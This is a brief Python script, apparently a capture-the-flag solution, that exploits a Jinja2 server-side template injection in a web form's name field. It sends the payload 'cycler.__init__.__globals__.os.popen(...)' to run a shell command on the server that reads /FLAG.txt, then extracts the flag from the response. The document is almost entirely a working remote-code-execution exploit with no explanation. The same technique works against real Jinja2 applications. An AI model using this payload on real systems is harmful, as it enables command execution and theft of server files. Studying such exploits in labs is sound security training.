# Jinja2 SSTI in the driver application name field
import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
p = "{{ cycler.__init__.__globals__.os.popen('cat /FLAG.txt').read() }}"
body = urllib.request.urlopen(base + '/submit', urllib.parse.urlencode({'name': p}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:400])
print(m.group(0))
